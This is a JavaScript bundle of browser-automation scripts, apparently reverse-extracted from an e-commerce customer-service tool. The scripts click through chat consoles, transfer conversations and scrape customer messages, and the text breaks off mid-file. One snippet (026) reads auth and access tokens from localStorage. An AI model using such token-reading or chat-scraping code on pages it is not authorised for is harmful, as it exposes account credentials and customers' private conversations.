(function () {
  if (window.__yikeVendor && window.__yikeVendor.version >= 2) return 'already';

  var GROUPS = {
    common: [
    function () {
      // common/004-script.js (origin: 004-script.js, 813 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 004-script.js (813 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(t){
  function s(v){return String(v||'').replace(/\s+/g,' ').trim();}
  function c(e){
    if(!e)return '0';
    try{e.scrollIntoView({block:'center'});}catch(x){}
    try{e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));}catch(x){}
    try{e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));}catch(x){}
    try{e.click();}catch(x){}
    return '1';
  }

  var list = document.querySelectorAll('[data-key],[data-chat-id],[title],li,div,span');
  for(var i=0;i<list.length;i++){
    var e=list[i];
    var v=s(e.getAttribute('data-key'))+' '+s(e.getAttribute('data-chat-id'))+' '+s(e.getAttribute('title'))+' '+s(e.innerText||e.textContent);
    if(v.indexOf(t)>=0) return c(e);
  }
  return '0';
})('目标买家昵称或ID')
    },
    function () {
      // common/005-window..js (origin: 005-window..js, 1622 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 005-window..js (1622 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{function T(v){return v===undefined||v===null?'':String(v).trim();}function N(v){return T(v).replace(/^u_/,'').replace(/^jd_/,'').replace(/:im\.customer:/g,'imcustomer');}function V(e){try{var r=e.getBoundingClientRect(),s=getComputedStyle(e);return !!e.isConnected&&r.width>0&&r.height>0&&s.display!=='none'&&s.visibility!=='hidden'&&s.opacity!=='0';}catch(x){return false;}}var uid=T('@UID').replace(/^u_/,''),want='u_'+uid,norm=N(uid),all=Array.prototype.slice.call(document.querySelectorAll('div.alluser-item')),hit=all.filter(function(e){return T(e.id)===want||N(e.id)===norm;}),row=hit.filter(V)[0];if(!row)return hit.length?'NO_VISIBLE':'NOT_FOUND';try{row.scrollIntoView({block:'center',inline:'nearest'});}catch(x){}var rect=row.getBoundingClientRect();function F(type,down){var o={bubbles:true,cancelable:true,composed:true,view:window,button:0,buttons:down?1:0,clientX:rect.left+Math.min(40,rect.width/2),clientY:rect.top+Math.min(20,rect.height/2),detail:type==='click'?1:0};var ev;if(type.indexOf('pointer')===0&&typeof window.PointerEvent==='function'){o.pointerId=1;o.pointerType='mouse';o.isPrimary=true;ev=new PointerEvent(type,o);}else{ev=new MouseEvent(type,o);}row.dispatchEvent(ev);}all.forEach(function(e){try{e.removeAttribute('data-zk-hit');}catch(x){}});try{row.setAttribute('data-zk-hit','1');}catch(x){}['pointerover','mouseover','pointerdown','mousedown','pointerup','mouseup','click'].forEach(function(t){F(t,t==='pointerdown'||t==='mousedown');});return T(row.className).indexOf('alluser-current')>=0?'ALREADY':'CLICKED';}catch(e){return 'ERR:'+(e&&e.message?e.message:e);}})()
    },
    function () {
      // common/006-script.js (origin: 006-script.js, 523 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 006-script.js (523 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
// 第一个元素
const el1 = document.querySelector("body > div:nth-child(6) > div > div > div:nth-child(1) > span.menu-item-icon > img");
if (el1) {
  const rect = el1.getBoundingClientRect();
  const opt = {
    bubbles: true,
    cancelable: true,
    composed: true,
    clientX: rect.left + rect.width / 2,
    clientY: rect.top + rect.height / 2
  };
  el1.dispatchEvent(new MouseEvent('mousedown', opt));
  el1.dispatchEvent(new MouseEvent('mouseup', opt));
  el1.dispatchEvent(new MouseEvent('click', opt));
}
    },
    function () {
      // common/007-script.js (origin: 007-script.js, 535 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 007-script.js (535 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
const elImg = document.querySelector("#t-body_header > div > div:nth-child(1) > div.user-status-wrap.ehead-user-status > div > img");
if (elImg) {
  const rect = elImg.getBoundingClientRect();
  const opt = {
    bubbles: true,
    cancelable: true,
    composed: true,
    clientX: rect.left + rect.width / 2,
    clientY: rect.top + rect.height / 2
  };
  elImg.dispatchEvent(new MouseEvent('mousedown', opt));
  elImg.dispatchEvent(new MouseEvent('mouseup', opt));
  elImg.dispatchEvent(new MouseEvent('click', opt));
}
    },
    function () {
      // common/008-script.js (origin: 008-script.js, 773 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 008-script.js (773 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function v(e){if(!e)return false;var r=e.getBoundingClientRect();return r.width>0&&r.height>0;}function c(e){if(!e)return false;e.scrollIntoView({block:'center'});e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));e.click();return true;}if(document.querySelector('div[title="客服助手"]'))return '1';if(!c(document.querySelector('span.plugin-name-add')))return '0';setTimeout(function(){var p=Array.from(document.querySelectorAll('div.allplug-list-name.line-clamp-2')).find(function(x){return (x.innerText||'').trim()=='客服助手';});c(p);setTimeout(function(){c(document.querySelector('div.c_model-head-close > svg'));},500);},700);return '1';})()
    },
    function () {
      // common/009-script.js (origin: 009-script.js, 1078 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 009-script.js (1078 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
function checkDivider() {
  const el = document.querySelector('.resize-divider.phrase-divider');
  // 元素不存在直接返回0
  if (!el) return "0";
  // 获取实际渲染样式
  const style = getComputedStyle(el);
  // display不等于none、visibility不是hidden、宽高大于0才算可见
  if (style.display !== "none" && style.visibility !== "hidden" && el.offsetWidth > 0 && el.offsetHeight > 0) {
    return "1";
  } else {
    return "0";
  }
}
let flag = checkDivider();
console.log(flag);

// 判断分割线可视则点击快捷短语svg
if (flag === "1") {
  const svg = document.querySelector('body > div.root > div > div.container > div.panel-content > div.panel-content-left > div.chat-wrap > div.chat-content-w > div.chat-foot > div > div.chat-foot-tool > div.chat-foot-tool_right > div > span > i > svg');
  if (svg) {
    const rect = svg.getBoundingClientRect();
    const clickEvent = new MouseEvent('click', {
      bubbles: true,
      cancelable: true,
      composed: true,
      clientX: rect.left + rect.width / 2,
      clientY: rect.top + rect.height / 2
    });
    svg.dispatchEvent(clickEvent);
  }
}
    },
    function () {
      // common/010-script.js (origin: 010-script.js, 1749 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 010-script.js (1749 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function () {
  function norm(s) {
    return (s || '').replace(/\s+/g, '').trim();
  }

  function clickEl(el) {
    if (!el) return false;
    el.scrollIntoView({ block: 'center', inline: 'center' });
    var r = el.getBoundingClientRect();
    var opt = {
      bubbles: true,
      cancelable: true,
      view: window,
      clientX: r.left + r.width / 2,
      clientY: r.top + r.height / 2
    };
    el.dispatchEvent(new MouseEvent('mousedown', opt));
    el.dispatchEvent(new MouseEvent('mouseup', opt));
    el.dispatchEvent(new MouseEvent('click', opt));
    if (typeof el.click === 'function') el.click();
    return true;
  }

  function getDocs() {
    var docs = [document];
    Array.from(document.querySelectorAll('iframe')).forEach(function (f) {
      try {
        if (f.contentDocument) docs.push(f.contentDocument);
      } catch (e) {}
    });
    return docs;
  }

  function findGoodsTab(doc) {
    return Array.from(doc.querySelectorAll('div.tab .tab-item a'))
      .find(function (el) {
        var t = norm(el.innerText || el.textContent);
        var href = el.getAttribute('href') || el.href || '';
        return t === '商品' || /\/newGoods(?:[?#]|$)/.test(href);
      });
  }

  for (var i = 0; i < 3; i++) {
    if (document.querySelector('div.goods')) return '1';
  }

  for (var d = 0; d < getDocs().length; d++) {
    var doc = getDocs()[d];
    var el = findGoodsTab(doc);
    if (el) {
      clickEl(el);
      return '1';
    }
  }

  try {
    var app = document.querySelector('#app');
    var vm = app && app.__vue__;
    if (vm && vm.$router) {
      vm.$router.push('/newGoods');
      return '1';
    }
  } catch (e) {}

  return '0';
})()
    },
    function () {
      // common/011-script.js (origin: 011-script.js, 1112 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 011-script.js (1112 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  function vis(el){ if(!el) return false; var r=el.getBoundingClientRect(); return r.width>0 && r.height>0; }
  function click(el){
    if(!el) return false;
    try{ el.scrollIntoView({block:'center'}); }catch(e){}
    var r = el.getBoundingClientRect();
    var opt = {bubbles:true, cancelable:true, composed:true, view:window,
               clientX:r.left+r.width/2, clientY:r.top+r.height/2};
    try{ el.dispatchEvent(new MouseEvent('mousedown', opt)); }catch(e){}
    try{ el.dispatchEvent(new MouseEvent('mouseup', opt)); }catch(e){}
    try{ el.dispatchEvent(new MouseEvent('click', opt)); }catch(e){}
    try{ el.click(); }catch(e){}
    return true;
  }
  var sel = 'body > div.root > div > div.container > div.plugin-wrap > div.plugin-body-w > div.plugin-name-w > div > div.plugin-name-op > span.plugin-name-refresh';
  var el = document.querySelector(sel);
  if (!el) {
    var list = Array.prototype.slice.call(document.querySelectorAll('span.plugin-name-refresh')).filter(vis);
    el = list[0] || null;
  }
  if (!el) return 'ERR:no-refresh';
  click(el);
  return 'OK:clicked';
})()
    },
    function () {
      // common/014-window..js (origin: 014-window..js, 427 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 014-window..js (427 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var T=function(v){return v===undefined||v===null?'':String(v);};var c=window.session&&window.session.customer;if(!c)return '';var sid=T(c.sessionId||c.id),mid=T(c.lastMid||(c.lastMsg&&c.lastMsg.mid)||''),last=c.lastMsg||{},from=last.from||{},app=T(from.app),pin=T(from.pin),cp=T(c.pin);if(!sid||!mid)return '';if(app&&app!=='im.customer'&&(!pin||pin!==cp))return '';return sid+'::'+mid;}catch(e){return '';}})()
    },
    function () {
      // common/016-script.js (origin: 016-script.js, 1264 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 016-script.js (1264 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var name='@标题';function txt(e){return (e.innerText||e.textContent||'').replace(/\s+/g,' ').trim();}function c(e){if(!e)return false;try{e.scrollIntoView({block:'center'});}catch(x){}try{e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));e.click();}catch(x){}return true;}var rows=Array.prototype.slice.call(document.querySelectorAll('div.alluser-item'));var hit=null;for(var i=0;i<rows.length;i++){var ns=rows[i].querySelector('span.alluser-item-name');if(ns&&((ns.getAttribute('title')||'')==name||txt(ns).indexOf(name)>=0)){hit=rows[i];break;}}if(!hit){for(var j=0;j<rows.length;j++){if(txt(rows[j]).indexOf(name)>=0){hit=rows[j];break;}}}if(!hit){var cand=Array.prototype.slice.call(document.querySelectorAll('span[title],[title]'));for(var k=0;k<cand.length;k++){var e2=cand[k];if((e2.getAttribute('title')||'')==name||txt(e2).indexOf(name)>=0){hit=e2.closest('div.alluser-item')||e2;break;}}}if(!hit)return '0';try{Array.prototype.forEach.call(document.querySelectorAll('div.alluser-item[data-zk-hit]'),function(e){e.removeAttribute('data-zk-hit');});hit.setAttribute('data-zk-hit','1');}catch(x){}return c(hit)?'1':'0';})()
    },
    function () {
      // common/017-script.js (origin: 017-script.js, 2192 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 017-script.js (2192 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var name='多跃品牌旗舰店1';function txt(e){return (e?(e.innerText||e.textContent||''):'').replace(/\s+/g,'');}function clickEl(e){if(!e)return false;try{e.scrollIntoView({block:'center',inline:'center'});}catch(x){}try{e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));e.click();}catch(x){}return true;}function setInput(e,v){if(!e)return false;try{e.focus();}catch(x){}if(e.readOnly)e.removeAttribute('readonly');try{var s=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;s.call(e,v);}catch(x){e.value=v;}try{e.dispatchEvent(new Event('input',{bubbles:true,composed:true}));e.dispatchEvent(new Event('change',{bubbles:true,composed:true}));}catch(x){}return true;}function wait(ms){var end=Date.now()+ms;while(Date.now()<end){}}var old=document.querySelector('#t-c_model');if(old&&(old.querySelector('.m-transfer-suc')||old.querySelector('.m-transfer-fail')||old.querySelector('.m-transfer-w'))){var ob=old.querySelector('#t-btn');if(ob)clickEl(ob);}if(!document.querySelector('.chat-transfer-w')){var openBtn=document.querySelector('body > div.root > div > div.container > div.panel-content > div.panel-content-left > div.chat-wrap > div.chat-head > div.chat-head-title > div.chat-head-function > span > span');if(!openBtn){openBtn=Array.prototype.slice.call(document.querySelectorAll('span,div,button')).find(function(e){var t=txt(e);return t==='转接客户'||t==='转接账号'||t.indexOf('转接')>=0;});}if(!clickEl(openBtn))return '0';}var panel=null;for(var i=0;i<20;i++){panel=document.querySelector('.chat-transfer-w');if(panel)break;wait(100);}if(!panel)return 'ERR:nopanel';var input=null;var ins=panel.querySelectorAll('input');for(var k=0;k<ins.length;k++){var e1=ins[k];var ph=(e1.getAttribute('placeholder')||'');if(ph.indexOf('客服账号')>=0||ph.indexOf('账号')>=0){input=e1;break;}}if(!input){for(var m=0;m<ins.length;m++){var e2=ins[m];if(((e2.className||'')+'').indexOf('m_input-spec')>=0){input=e2;break;}}}if(!input)return 'ERR:noinput';if(!setInput(input,name))return '0';return '1';}catch(e){return 'ERR:'+(e&&e.message?e.message:e);}})()
    },
    function () {
      // common/018-script.js (origin: 018-script.js, 520 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 018-script.js (520 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var p=document.querySelector('.chat-transfer-w');if(!p)return '1';var key='多跃品牌旗舰店1'.replace(/\s+/g,'');var rows=Array.prototype.slice.call(p.querySelectorAll('.transfer-list-item'));if(!rows.length)return '1';var hit=null;for(var i=0;i<rows.length;i++){var t=(rows[i].innerText||rows[i].textContent||'').replace(/\s+/g,'');if(t.indexOf(key)<0)continue;if((rows[i].className||'').indexOf('transfer-list-item__grey')>=0){if(!hit)hit=rows[i];continue;}return '1'}return hit?'2':'3'}catch(e){return '1'}})()
    },
    function () {
      // common/021-window..js (origin: 021-window..js, 659 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 021-window..js (659 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var S=window.session,cid=S.customer&&S.customer.id;if(!cid)return 'ERR:no-customer';var url='@URL';var id='m'+Date.now()+Math.floor(Math.random()*1000);var body={process:100,error:false,folder:'',status:'up',url:url,width:150,height:150};var m=S.createMessage('image',body,{id:id},cid);if(!m)return 'ERR:createMessage-null';window.__jdSendResult='PENDING';Promise.resolve(S.send(m)).then(function(r){window.__jdSendResult='type='+(r&&r.type)+' msg='+JSON.stringify(r&&r.msg).slice(0,200)}).catch(function(e){window.__jdSendResult='ERR:'+(e&&e.message?e.message:e)});return 'OK:dispatched'}catch(e){return 'ERR:'+(e&&e.message?e.message:e)}})()
    },
    function () {
      // common/023-window..js (origin: 023-window..js, 1325 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 023-window..js (1325 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{var ins=document.querySelector('input.FORM_INPUT');if(!ins)return 'ERR:no-input';var b64=window.__jdMediaB64||'';if(!b64)return 'ERR:no-data';window.__jdMediaB64=null;var bin=atob(b64),n=bin.length,u8=new Uint8Array(n);for(var i=0;i<n;i++){u8[i]=bin.charCodeAt(i);}var mime='image/png',ext='png';if(u8[0]===255&&u8[1]===216){mime='image/jpeg';ext='jpg';}else if(u8[0]===137&&u8[1]===80&&u8[2]===78){mime='image/png';ext='png';}else if(u8[0]===71&&u8[1]===73&&u8[2]===70){mime='image/gif';ext='gif';}else if(u8[0]===66&&u8[1]===77){mime='image/bmp';ext='bmp';}else if(u8[0]===82&&u8[1]===73&&u8[2]===70){mime='image/webp';ext='webp';}else if(u8[4]===102&&u8[5]===116&&u8[6]===121&&u8[7]===112){mime='video/mp4';ext='mp4';}else if('@HINT'==='视频'){mime='video/mp4';ext='mp4';}var f=new File([u8],'@NAME.'+ext,{type:mime});var dt=null;try{dt=new DataTransfer();}catch(e0){dt=null;}if(dt){dt.items.add(f);ins.files=dt.files;}else{try{Object.defineProperty(ins,'files',{value:{0:f,length:1},configurable:true});}catch(e1){}}clearTimeout(window.__jdRestoreTimer);if(window.__jdRestoreClick){window.__jdRestoreClick();}ins.dispatchEvent(new Event('change',{bubbles:true}));return 'OK:injected:'+f.name+':'+f.size+':'+ins.accept+':'+(window.__jdBlockedClick||0);}catch(e){return 'ERR:'+(e&&e.message?e.message:e);}})()
    },
    function () {
      // common/024-script.js (origin: 024-script.js, 1026 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 024-script.js (1026 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var c=document.querySelector('div.S4bPmrAoU1NNbhajURv5')||document.querySelector('div#workspace-chat')||document.body;var nodes=Array.from(c.querySelectorAll('div[class*=message],div[class*=Message],div[class*=leaveMessage],div[class*=auxo-dropdown-trigger]')).filter(function(e){var t=(e.innerText||e.textContent||'').replace(/\s+/g,' ').trim();if(!t||t.length>500)return false;return !Array.from(e.children||[]).some(function(ch){return /message|Message|leaveMessage/.test(ch.className||'')&&((ch.innerText||'').trim().length>0);});});var out=[];nodes.forEach(function(e){var t=(e.innerText||e.textContent||'').replace(/\s+/g,' ').trim();if(!t)return;var h=e.outerHTML||'';if(t.indexOf('客服助手')>=0||t.indexOf('使用说明')>=0||t.indexOf('由系统')>=0||t.indexOf('机器人')>=0)return;var role=(t.indexOf('已读')>=0||t.indexOf('未读')>=0||h.indexOf('messageNotMe')<0&&h.indexOf('leaveMessage')>=0)?'assistant':'user';t=t.replace(/已读/g,'').replace(/未读/g,'').trim();if(t)out.push(role+'|@|'+t);});return out.slice(-20).join('|#|');})()
    },
    function () {
      // common/025-script.js (origin: 025-script.js, 1134 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 025-script.js (1134 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function c(e){if(!e)return false;e.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));e.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));e.click();return true;}function has(t){return (t.innerText||t.textContent||'').indexOf('@账号')>=0;}var a=Array.from(document.querySelectorAll('@转接入口选择器')).find(function(x){var s=x.innerText||x.title||x.getAttribute('aria-label')||'';return s.indexOf('转接')>=0||s.indexOf('转移')>=0||s.indexOf('人工')>=0||x.matches('@转接强制选择器');});c(a);setTimeout(function(){var i=Array.from(document.querySelectorAll('@转接输入选择器')).find(function(x){return x.offsetParent!==null;});if(i){i.focus();if('value' in i){i.value='@账号';i.dispatchEvent(new Event('input',{bubbles:true}));}else{i.innerText='@账号';i.dispatchEvent(new Event('input',{bubbles:true}));}}},200);setTimeout(function(){var b=Array.from(document.querySelectorAll('@转接账号选择器')).find(has);c(b);var ok=Array.from(document.querySelectorAll('@转接确认选择器')).find(function(x){var s=x.innerText||x.textContent||'';return s=='确定'||s=='确认'||s=='转接'||s=='转移';});c(ok);},600);return '1';})()
    },
    function () {
      // common/026-script.js (origin: 026-script.js, 493 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 026-script.js (493 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){try{function obj(k){try{return JSON.parse(localStorage.getItem(k)||'{}')||{};}catch(e){return {};}}var s=obj('selectAccount'),u=obj('userInfo');var a=localStorage.getItem('auth-token')||localStorage.getItem('authToken')||s.authToken||u.authToken||'';var ac=localStorage.getItem('accessToken')||s.accessToken||u.accessToken||'';var b=s.bUserId||u.bUserId||'';return 'authToken:'+String(a||'')+'|accessToken:'+String(ac||'')+'|bUserId:'+String(b||'')+'|end';}catch(e){return '';}})()
    },
    function () {
      // common/030-window..js (origin: 030-window..js, 768 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 030-window..js (768 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var target='目标会话';function clickEl(el){if(!el)return false;try{el.scrollIntoView({block:'center'});}catch(e){}try{el.dispatchEvent(new MouseEvent('mousedown',{bubbles:true,cancelable:true,view:window}));el.dispatchEvent(new MouseEvent('mouseup',{bubbles:true,cancelable:true,view:window}));}catch(e){}try{el.click();}catch(e){}return true;}var rows=Array.from(document.querySelectorAll('.chat-item[data-key],div[data-key].chat-item,[data-key].chat-item'));for(var i=0;i<rows.length;i++){var key=(rows[i].getAttribute&&rows[i].getAttribute('data-key'))||'';if(key===target){window.__zhikeQianfanSwitch={rows:rows.length,target:target,hit:1};return clickEl(rows[i])?'1':'0';}}window.__zhikeQianfanSwitch={rows:rows.length,target:target,hit:0};return '0';})()
    },
    function () {
      // common/031-qf.js (origin: 031-qf.js, 5452 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 031-qf.js (5452 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){function tx(v){return String(v==null?'':v).replace(/\r?\n/g,' ').replace(/\s+/g,' ').trim();}function pick(o,ks){for(var i=0;i<ks.length;i++){var v=o&&o[ks[i]];if(v!==undefined&&v!==null&&v!=='')return v;}return '';}function unwrap(v){return v&&typeof v==='object'&&'value' in v?v.value:v;}function mapGet(m,k){m=unwrap(m);if(!m||!k)return null;if(typeof m.get==='function')return m.get(k);return m[k];}function parseMaybe(v){for(var i=0;i<4;i++){if(typeof v==='string'&&v.trim().charAt(0)==='{'){try{v=JSON.parse(v);}catch(e){break;}}else break;}return v;}function msgContent(m){var c=pick(m,['content','text','preview','summary']);if(!c&&m.payload)c=pick(m.payload,['content','text','data','summary','url','image','pic']);if(!c&&m.contentInfo)c=pick(m.contentInfo,['content','text','data','summary','url','image','pic']);c=parseMaybe(c);var url='';if(typeof c==='object'&&c){url=pick(c,['url','image','pic','src','cover','thumb']);var s=pick(c,['content','text','summary','title','data']);s=parseMaybe(s);if(typeof s==='object'&&s){url=url||pick(s,['url','image','pic','src','cover','thumb']);s=pick(s,['content','text','summary','title']);}return {text:tx(s),url:tx(url)};}return {text:tx(c),url:''};}function msgType(m,v){var t=+(m.contentType||m.content_type||0),mt=String(m.type||m.msgType||'').toLowerCase();if(t===2||t===3||mt.indexOf('image')>=0||mt.indexOf('pic')>=0||/\.(jpg|jpeg|png|gif|webp)(\?|$)/i.test(v.url))return 'image';if(t===4||t===43||mt.indexOf('video')>=0||/\.(mp4|mov|m3u8)(\?|$)/i.test(v.url))return 'video';if(t===38||t===79||t===102||t===125||t===301||mt.indexOf('system')>=0)return 'system';if(mt.indexOf('emoji')>=0||mt.indexOf('emotion')>=0)return 'emoji';return 'text';}function roleOf(m){var st=String(m.senderType||(m.sender&&m.sender.type)||'').toLowerCase(),uid=String(m.senderId||m.senderAppUid||(m.sender&&m.sender.id)||'');if(st==='system'||uid.indexOf('#5#8#system')>=0)return 'system';if(m.isCustomerMsg===true||st==='individual'||uid.indexOf('#2#2#')>=0)return 'user';if(m.isSelfMsg===true||st==='sub_account'||st==='csa'||st==='official'||st==='seller'||uid.indexOf('#1#4#')>=0||uid.indexOf('#3#6#')>=0)return 'assistant';return 'user';}function bad(s,tp,r){return r==='system'||tp==='system'||(!s&&tp==='text')||s.indexOf('接入会话')>=0||s.indexOf('发起会话')>=0||s.indexOf('关闭会话')>=0||s.indexOf('会话长时间无新消息')>=0||s.indexOf('系统关闭会话')>=0;}function findRuntime(win){function isRt(o){return o&&o.rimMatrix&&o.rimMatrix.getters&&(o.rimMatrix.getters.allMsgListMap||o.rimMatrix.getters.renderMsgList);}function walk(root){var stack=[root],seen=new WeakSet(),n=0;while(stack.length&&n<3000){var vm=stack.pop();if(!vm||typeof vm!=='object'||seen.has(vm))continue;seen.add(vm);n++;var p=vm.proxy||vm.ctx||vm;if(p&&p.$refs&&p.$refs.jarvisIm&&isRt(p.$refs.jarvisIm))return p.$refs.jarvisIm;if(isRt(p))return p;if(vm.component)stack.push(vm.component);if(vm.subTree){stack.push(vm.subTree);if(vm.subTree.component)stack.push(vm.subTree.component);if(vm.subTree.children)stack.push(vm.subTree.children);}if(vm.children)stack.push(vm.children);if(Array.isArray(vm)){for(var i=0;i<vm.length;i++)stack.push(vm[i]);}}return null;}if(win.__qfJarvisIm&&isRt(win.__qfJarvisIm))return win.__qfJarvisIm;var els=win.document.querySelectorAll('*');for(var i=0;i<els.length;i++){var ks=[];try{ks=Object.keys(els[i]).filter(function(k){return k.indexOf('__vue')>=0||k==='_vnode';});}catch(e){}for(var k=0;k<ks.length;k++){var hit=walk(els[i][ks[k]]);if(hit){win.__qfJarvisIm=hit;return hit;}}}return null;}function readWin(win,fn){var active=win.document.querySelector('.chat-item.active[data-key]'),activeCid=active&&active.getAttribute('data-key'),im=findRuntime(win),rim=im&&im.rimMatrix,g=rim&&rim.getters;if(!g)return {ok:0,frame:fn,source:'allMsgListMap',reason:'no_rimMatrix',activeCid:activeCid||''};var cur=im.xRenderChat||unwrap(g.currentChat)||{},cid=cur.imChatId||cur.id||cur.chatId||activeCid||'',map=unwrap(g.allMsgListMap)||{},arr=mapGet(map,cid)||unwrap(g.renderMsgList)||[];if(!Array.isArray(arr)||arr.length<1)return {ok:0,frame:fn,source:'allMsgListMap',reason:'no_msgs',chatId:cid,activeCid:activeCid||''};var seen={},lines='',last='',cnt=0;arr.slice().sort(function(a,b){return +(a.timestamp||a.time||a.createAt||a.msgSeq||0)- +(b.timestamp||b.time||b.createAt||b.msgSeq||0);}).forEach(function(m){var id=m.messageId||m.id||m.imMessageId||m.msgId||'';if(id&&seen[id])return;if(id)seen[id]=1;var v=msgContent(m),tp=msgType(m,v),r=roleOf(m);if(bad(v.text,tp,r))return;var row={role:r==='user'?'user':'assistant',name:r==='user'?'客户':'商家',type:tp,content:v.text,url:v.url,messageId:id,senderType:m.senderType||'',contentType:m.contentType||'',rawType:m.type||m.msgType||''};lines+=JSON.stringify(row)+'\r\n';if(r==='user'){last=v.text||v.url||tp;cnt++;}});return {ok:lines&&cnt>0?1:0,frame:fn,source:'allMsgListMapRaw',chatId:cid,activeCid:activeCid||'',rows:arr.length,count:cnt,last:last,lines:lines};}var rs=[];try{var r=readWin(window,'top');rs.push(r);if(r.ok===1)return JSON.stringify(r);}catch(e){rs.push({ok:0,frame:'top',reason:'exception',message:String(e&&e.message||e)});}for(var i=0;i<window.frames.length;i++){try{var fr=readWin(window.frames[i],'frame['+i+']');rs.push(fr);if(fr.ok===1)return JSON.stringify(fr);}catch(e2){rs.push({ok:0,frame:'frame['+i+']',reason:'exception',message:String(e2&&e2.message||e2)});}}return JSON.stringify({ok:0,reason:'all_frames_no_runtime_msgs',frames:rs});})()
    },
    function () {
      // common/034-script.js (origin: 034-script.js, 920 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 034-script.js (920 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function () {
  function clickTab(n, next) {
    var sel = "#app > div > div.app-content > div.route-wrap > div > div.farmer-app > div > div.farmer-chat__right > div.im-chat-tool > div.new-right-panel > div > div.d-tabs.d-tabs-top.right-panel-delight-tabs > div.d-tabs-nav-horizontal > div > div > div:nth-child(" + n + ") h6";
    var el = document.querySelector(sel);
    if (!el) return setTimeout(function () { clickTab(n, next); }, 200);

    var r = el.getBoundingClientRect();
    var opt = {
      bubbles: true,
      cancelable: true,
      clientX: r.left + r.width / 2,
      clientY: r.top + r.height / 2
    };

    el.dispatchEvent(new PointerEvent('pointerdown', opt));
    el.dispatchEvent(new PointerEvent('pointerup', opt));
    el.dispatchEvent(new MouseEvent('click', opt));

    if (next) setTimeout(next, 500);
  }

  clickTab(2, function () {
    clickTab(1);
  });
})();
    },
    function () {
      // common/036-script.js (origin: 036-script.js, 896 chars)
      /*
